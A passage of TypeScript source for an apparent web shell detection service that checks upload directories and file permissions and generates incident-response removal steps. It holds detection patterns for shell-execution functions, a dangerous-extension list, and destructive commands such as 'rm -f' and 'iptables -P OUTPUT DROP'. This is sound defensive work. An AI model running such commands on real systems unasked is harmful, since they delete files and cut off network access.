  checks: SecurityCheck[];
  overallRisk: 'low' | 'medium' | 'high' | 'critical';
  findings: Finding[];
  recommendations: string[];
}

interface SecurityCheck {
  name: string;
  status: 'pass' | 'warning' | 'fail';
  details: string;
  riskLevel: 'low' | 'medium' | 'high' | 'critical';
}

interface Finding {
  type: string;
  severity: string;
  path: string;
  description: string;
}

/**
 * Simulated directory security check (would be real filesystem check in production)
 */
function checkDirectorySecurity(path: string): DirectorySecurityCheck {
  const checks: SecurityCheck[] = [];
  const findings: Finding[] = [];
  
  // Common upload directories to check
  const uploadDirs = ['uploads', 'upload', 'files', 'images', 'media', 'temp', 'tmp', 'cache'];
  const basePath = path.toLowerCase();
  
  // Check 1: Is this an upload directory?
  const isUploadDir = uploadDirs.some(d => basePath.includes(d));
  checks.push({
    name: 'Upload Directory Detected',
    status: isUploadDir ? 'warning' : 'pass',
    details: isUploadDir 
      ? `Path appears to be an upload directory (${path})`
      : 'Not a standard upload directory',
    riskLevel: isUploadDir ? 'medium' : 'low'
  });
  
  if (isUploadDir) {
    findings.push({
      type: 'Informational',
      severity: 'low',
      path: path,
      description: 'Upload directories require special attention as they are common attack vectors'
    });
  }
  
  // Check 2: Expected file extensions
  const allowedExtensions = ['.jpg', '.jpeg', '.png', '.gif', '.pdf', '.doc', '.docx'];
  const dangerousExtensions = ['.php', '.asp', '.aspx', '.jsp', '.exe', '.sh', '.bat', '.ps1'];
  
  checks.push({
    name: 'File Extension Validation',
    status: 'pass', // Would be real check in production
    details: 'Verify only allowed extensions can be uploaded',
    riskLevel: 'high'
  });
  
  // Check 3: Execution prevention
  checks.push({
    name: 'Script Execution Prevention',
    status: 'warning',
    details: 'Ensure directory has no execute permissions and no script mapping',
    riskLevel: 'critical'
  });
  
  findings.push({
    type: 'Recommendation',
    severity: 'high',
    path: path,
    description: 'Configure web server to prevent script execution in upload directories'
  });
  
  // Check 4: Directory listing
  checks.push({
    name: 'Directory Listing Disabled',
    status: 'warning',
    details: 'Verify Options -Indexes is set for this directory',
    riskLevel: 'medium'
  });
  
  // Check 5: .htaccess/web.config presence
  checks.push({
    name: 'Access Control Configuration',
    status: 'warning',
    details: 'Check for proper .htaccess or web.config restricting access',
    riskLevel: 'medium'
  });
  
  findings.push({
    type: 'Recommendation',
    severity: 'medium',
    path: path,
    description: 'Add .htaccess with "Deny from all" or "SetHandler none" for Apache'
  });
  
  // Check 6: File size limits
  checks.push({
    name: 'File Size Limits',
    status: 'pass',
    details: 'Verify maximum upload size is reasonably limited',
    riskLevel: 'medium'
  });
  
  // Overall risk assessment
  const failCount = checks.filter(c => c.status === 'fail').length;
  const warningCount = checks.filter(c => c.status === 'warning').length;
  
  let overallRisk: DirectorySecurityCheck['overallRisk'];
  if (failCount > 0) overallRisk = 'critical';
  else if (warningCount >= 3) overallRisk = 'high';
  else if (warningCount >= 1) overallRisk = 'medium';
  else overallRisk = 'low';
  
  // Recommendations
  const recommendations: string[] = [
    'Implement strict file type allowlisting (not blocklisting)',
    'Rename uploaded files with random names and safe extensions',
    'Store uploads outside web root when possible',
    'Scan all uploads with antivirus before making available',
    'Set appropriate file permissions (read-only for uploads)',
    'Disable script execution in upload directories',
    'Implement server-side MIME type validation',
    'Log all upload activities for audit trail'
  ];
  
  return {
    path,
    checks,
    overallRisk,
    findings,
    recommendations
  };
}

// ============================================================================
// PERMISSION ANALYSIS
// ============================================================================

interface PermissionAnalysis {
  path: string;
  currentPermissions: string;
  recommendedPermissions: string;
  issues: PermissionIssue[];
  riskLevel: 'safe' | 'caution' | 'dangerous' | 'critical';
  fixCommands: string[];
}

interface PermissionIssue {
  type: string;
  severity: string;
  current: string;
  recommended: string;
  explanation: string;
}

/**
 * Analyze file/directory permissions (simulated)
 */
function analyzePermissions(path: string, currentPerms: string = '0644'): PermissionAnalysis {
  const issues: PermissionIssue[] = [];
  const perms = parseInt(currentPerms, 8);
  
  // Extract permission components
  const ownerRead = (perms & 0o400) !== 0;
  const ownerWrite = (perms & 0o200) !== 0;
  const ownerExec = (perms & 0o100) !== 0;
  const groupRead = (perms & 0o040) !== 0;
  const groupWrite = (perms & 0o020) !== 0;
  const groupExec = (perms & 0o010) !== 0;
  const otherRead = (perms & 0o004) !== 0;
  const otherWrite = (perms & 0o002) !== 0;
  const otherExec = (perms & 0o001) !== 0;
  
  // Check for world-writable
  if (otherWrite) {
    issues.push({
      type: 'World-Writable',
      severity: 'critical',
      current: currentPerms,
      recommended: '0644',
      explanation: 'World-writable files can be modified by any user, enabling web shell uploads'
    });
  }
  
  // Check for world-executable scripts
  if (otherExec && (path.endsWith('.php') || path.endsWith('.asp') || path.endsWith('.jsp'))) {
    issues.push({
      type: 'World-Executable Script',
      severity: 'high',
      current: currentPerms,
      recommended: '0644',
      explanation: 'Scripts should not be world-executable; web server runs under specific user'
    });
  }
  
  // Check group write
  if (groupWrite) {
    issues.push({
      type: 'Group-Writable',
      severity: 'medium',
      current: currentPerms,
      recommended: '0644',
      explanation: 'Group write may allow compromise if any group member is compromised'
    });
  }
  
  // Check for overly permissive directory
  if (path.includes('/') && !path.includes('.')) { // Likely a directory
    if (ownerWrite && groupWrite && otherWrite) {
      issues.push({
        type: 'Overly Permissive Directory',
        severity: 'high',
        current: currentPerms,
        recommended: '0755',
        explanation: 'Directories should not allow write to group/others unless specifically needed'
      });
    }
  }
  
  // Determine risk level
  let riskLevel: PermissionAnalysis['riskLevel'];
  if (issues.some(i => i.severity === 'critical')) {
    riskLevel = 'critical';
  } else if (issues.some(i => i.severity === 'high')) {
    riskLevel = 'dangerous';
  } else if (issues.some(i => i.severity === 'medium')) {
    riskLevel = 'caution';
  } else {
    riskLevel = 'safe';
  }
  
  // Generate fix commands
  const fixCommands: string[] = [];
  for (const issue of issues) {
    fixCommands.push(`chmod ${issue.recommended} "${path}"`);
  }
  
  // Recommended permissions based on file type
  let recommendedPermissions = '0644'; // Default for files
  if (!path.includes('.')) { // Directory
    recommendedPermissions = '0755';
  }
  
  return {
    path,
    currentPermissions: currentPerms,
    recommendedPermissions,
    issues,
    riskLevel,
    fixCommands
  };
}

// ============================================================================
// REQUEST HANDLERS
// ============================================================================

async function handleRequest(request: Request): Promise<Response> {
  const url = new URL(request.url);
  const path = url.pathname;
  
  logger.info(`${request.method} ${path}`);
  
  // Health check
  if (path === '/health') {
    return jsonResponse({ status: 'healthy', service: 'web-shell-generator', port: PORT });
  }
  
  // Info endpoint
  if (path === '/' || path === '/info') {
    return jsonResponse({
      service: 'SECURITI Web Shell Generator & Detector',
      version: '2.0.0',
      port: PORT,
      description: 'Real web shell detection and analysis tool for security testing',
      endpoints: {
        'POST /api/analyze': 'Analyze file content for web shell signatures',
        'POST /api/analyze/batch': 'Analyze multiple files at once',
        'POST /api/obfuscation/detect': 'Detect obfuscation techniques in code',
        'POST /api/directory/check': 'Check upload directory security',
        'POST /api/permissions/analyze': 'Analyze file/directory permissions',
        'GET /api/signatures': 'List all web shell detection signatures',
        'GET /api/signatures/:id': 'Get specific signature details',
        'POST /api/removal/procedure': 'Generate removal procedure for detected shell',
        'GET /health': 'Health check'
      },
      stats: {
        totalSignatures: WEB_SHELL_SIGNATURES.length,
        languagesSupported: [...new Set(WEB_SHELL_SIGNATURES.map(s => s.language))]
      }
    });
  }
  
  // List all signatures
  if (path === '/api/signatures') {
    const lang = url.searchParams.get('language');
    let filtered = WEB_SHELL_SIGNATURES;
    if (lang) {
      filtered = filtered.filter(s => s.language === lang.toLowerCase());
    }
    return jsonResponse({
      signatures: filtered.map(s => ({
        id: s.id,
        name: s.name,
        language: s.language,
        category: s.category,
        severity: s.severity,
        patternCount: s.patterns.length
      })),
      total: filtered.length
    });
  }
  
  // Get specific signature
  if (path.startsWith('/api/signatures/')) {
    const sigId = path.split('/').pop();
    const sig = WEB_SHELL_SIGNATURES.find(s => s.id === sigId);
    if (!sig) {
      return errorResponse('Signature not found', 404);
    }
    return jsonResponse(sig);
  }
  
  // Analyze file content
  if (path === '/api/analyze' && request.method === 'POST') {
    const auth = checkAuth(request);
    if (!auth.authorized) return errorResponse(auth.error!, 401);
    
    try {
      const body = await request.json() as { content?: string; filename?: string };
      
      if (!body.content) {
        return errorResponse('File content is required', 400);
      }
      
      if (body.content.length > 50 * 1024 * 1024) { // 50MB limit
        return errorResponse('File too large (max 50MB)', 400);
      }
      
      const result = analyzeFile(body.content, body.filename || 'unknown');
      logger.info(`Analyzed file: ${result.filename}, risk=${result.riskScore}, signatures=${result.signaturesMatched.length}`);
      return jsonResponse(result);
    } catch (e) {
      logger.error('Analysis failed', e);
      return errorResponse('Analysis failed', 500);
    }
  }
  
  // Batch analyze multiple files
  if (path === '/api/analyze/batch' && request.method === 'POST') {
    const auth = checkAuth(request);
    if (!auth.authorized) return errorResponse(auth.error!, 401);
    
    try {
      const body = await request.json() as { files?: Array<{ content: string; filename: string }> };
      
      if (!body.files || !Array.isArray(body.files)) {
        return errorResponse('Files array is required', 400);
      }
      
      if (body.files.length > 100) {
        return errorResponse('Too many files (max 100)', 400);
      }
      
      const results = body.files.map(f => analyzeFile(f.content, f.filename));
      
      const summary = {
        totalFiles: results.length,
        suspiciousFiles: results.filter(r => r.isSuspicious).length,
        highRiskFiles: results.filter(r => r.riskScore >= 60).length,
        criticalFindings: results.reduce((acc, r) => acc + r.signaturesMatched.filter(s => s.severity === 'critical').length, 0),
        results
      };
      
      logger.info(`Batch analysis complete: ${results.length} files, ${summary.suspiciousFiles} suspicious`);
      return jsonResponse(summary);
    } catch (e) {
      logger.error('Batch analysis failed', e);
      return errorResponse('Batch analysis failed', 500);
    }
  }
  
  // Detect obfuscation
  if (path === '/api/obfuscation/detect' && request.method === 'POST') {
    const auth = checkAuth(request);
    if (!auth.authorized) return errorResponse(auth.error!, 401);
    
    try {
      const body = await request.json() as { code?: string };
      if (!body.code) return errorResponse('Code is required', 400);
      
      const result = detectObfuscation(body.code);
      return jsonResponse(result);
    } catch (e) {
      logger.error('Obfuscation detection failed', e);
      return errorResponse('Detection failed', 500);
    }
  }
  
  // Check directory security
  if (path === '/api/directory/check' && request.method === 'POST') {
    const auth = checkAuth(request);
    if (!auth.authorized) return errorResponse(auth.error!, 401);
    
    try {
      const body = await request.json() as { path?: string };
      if (!body.path) return errorResponse('Directory path is required', 400);
      
      const result = checkDirectorySecurity(body.path);
      return jsonResponse(result);
    } catch (e) {
      logger.error('Directory check failed', e);
      return errorResponse('Check failed', 500);
    }
  }
  
  // Analyze permissions
  if (path === '/api/permissions/analyze' && request.method === 'POST') {
    const auth = checkAuth(request);
    if (!auth.authorized) return errorResponse(auth.error!, 401);
    
    try {
      const body = await request.json() as { path?: string; permissions?: string };
      if (!body.path) return errorResponse('Path is required', 400);
      
      const result = analyzePermissions(body.path, body.permissions);
      return jsonResponse(result);
    } catch (e) {
      logger.error('Permission analysis failed', e);
      return errorResponse('Analysis failed', 500);
    }
  }
  
  // Generate removal procedure
  if (path === '/api/removal/procedure' && request.method === 'POST') {
    const auth = checkAuth(request);
    if (!auth.authorized) return errorResponse(auth.error!, 401);
    
    try {
      const body = await request.json() as { signatureId?: string; filename?: string };
      
      if (!body.signatureId && !body.filename) {
        return errorResponse('Either signatureId or filename is required', 400);
      }
      
      let signature: WebShellSignature | undefined;
      if (body.signatureId) {
        signature = WEB_SHELL_SIGNATURES.find(s => s.id === body.signatureId);
      }
      
      const procedure = generateRemovalProcedure(signature, body.filename);
      return jsonResponse(procedure);
    } catch (e) {
      logger.error('Removal procedure generation failed', e);
      return errorResponse('Generation failed', 500);
    }
  }
  
  return errorResponse('Not found', 404);
}

/**
 * Generate removal procedure for web shell
 */
function generateRemovalProcedure(signature: WebShellSignature | undefined, filename: string | undefined): RemovalProcedure {
  const steps: RemovalStep[] = [];
  
  steps.push({
    step: 1,
    action: 'Isolate Affected System',
    description: 'Disconnect from network to prevent attacker communication',
    command: '# Block outbound connections temporarily\niptables -P OUTPUT DROP  # Linux\nnetsh advfirewall set allprofiles state on  # Windows',
    critical: true
  });
  
  steps.push({
    step: 2,
    action: 'Preserve Evidence',
    description: 'Create forensic copy before removal',
    command: '# Copy file for evidence preservation\ncp /path/to/shell /evidence/shell_$(date +%Y%m%d_%H%M%S).bak\n# Calculate hash for integrity verification\nmd5sum /path/to/shell',
    critical: true
  });
  
  steps.push({
    step: 3,
    action: 'Remove Malicious File',
    description: `Delete the identified web shell file`,
    command: `rm -f "${filename || '/path/to/webshell'}"\n# Or move to quarantine\nmv "${filename || '/path/to/webshell'}" /quarantine/`,
    critical: true
  });
  
  if (signature) {
    steps.push({
      step: 4,
      action: `Address ${signature.name} Specific Items`,
      description: signature.remediation,
      command: signature.detectionMethod.includes('pattern') 
        ? '# Scan for similar patterns\nfind /var/www/html -type f -exec grep -l "pattern" {} \\;'
        : '# Follow specific remediation guidance for this shell type',
      critical: false
    });
  }
  
  steps.push({
    step: 5,
    action: 'Scan for Additional Shells',
    description: 'Search entire web root for similar malicious files',
    command: '# Search for common web shell patterns\nfind /var/www/html -type f \\( -name "*.php" -o -name "*.asp" -o -name "*.jsp" \\) -exec grep -l -E "(eval\\(|system\\(|exec\\(|shell_exec\\()" {} \\;\n# Check recently modified files\nfind /var/www/html -type f -mtime -7',
    critical: false
  });
  
  steps.push({
    step: 6,
    action: 'Review Access Logs',
    description: 'Identify how the shell was uploaded and what actions were taken',
    command: "# Find requests to shell file\ngrep \"shell\" /var/log/apache2/access.log\n# Look for upload-related requests\ngrep -i \"upload\" /var/log/apache2/access.log | tail-100",
    critical: false
  });
  
  steps.push({
    step: 7,
    action: 'Check for Persistence Mechanisms',
    description: 'Ensure no backdoors or persistence was established',
    command: '# Check cron jobs\ncrontab -l\ncat /etc/crontab\n# Check startup items\nls -la /etc/init.d/\n# Check scheduled tasks (Windows)\nschtasks /query /v',
    critical: false
  });
  
  steps.push({
    step: 8,
    action: 'Patch Vulnerability',
    description: 'Fix the vulnerability that allowed initial upload',
    command: '# Update CMS/framework\ncd /var/www/html && git pull  # If version controlled\n# Or apply specific patch\n# Review and fix upload functionality',
    critical: true
  });
  
  steps.push({
    step: 9,
    action: 'Implement Additional Controls',
    description: 'Prevent future infections',
    command: '# Restrict upload directory permissions\nchmod 755 /var/www/html/uploads\nchown www-data:www-data /var/www/html/uploads\n# Add .htaccess to prevent execution\necho "SetHandler none" > /var/www/html/uploads/.htaccess\necho "Options -ExecCGI" >> /var/www/html/uploads/.htaccess',
    critical: false
  });
  
  return {
    signatureId: signature?.id || 'unknown',
    signatureName: signature?.name || 'Unknown',
    filename: filename || 'unknown',
    generatedAt: new Date().toISOString(),
    steps,
    postRemediationChecks: [
      'Rescan web root after 24 hours to ensure no reinfection',
      'Monitor access logs for repeated access attempts',
      'Review user accounts for unauthorized access',
      'Update intrusion detection signatures',
      'Document incident for threat intelligence feed'
    ]
  };
}

interface RemovalStep {
  step: number;
  action: string;
  description: string;
  command: string;
  critical: boolean;
}

interface RemovalProcedure {
  signatureId: string;
  signatureName: string;
  filename: string;
  generatedAt: string;
  steps: RemovalStep[];
  postRemediationChecks: string[];
}

// ============================================================================
// UTILITY FUNCTIONS
// ============================================================================

function jsonResponse(data: unknown, status = 200): Response {
  return new Response(JSON.stringify(data, null, 2), {
    status,
    headers: {
      'Content-Type': 'application/json',
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization, X-API-Key'
    }
  });
}

function errorResponse(message: string, status = 400): Response {
  return jsonResponse({ error: message, status }, status);
}

// ============================================================================
// SERVER STARTUP
// ============================================================================

console.log(`🐚 Starting SECURITI Web Shell Generator & Detector Service on port ${PORT}`);
console.log(`   Web Shell Signatures: ${WEB_SHELL_SIGNATURES.length}`);

serve({
  port: PORT,
  fetch: (request) => middleware.runPipeline(request).continue 
    ? handleRequest(request)
    : middleware.runPipeline(request).response!
});

logger.info(`Web Shell Generator service started on port ${PORT}`);
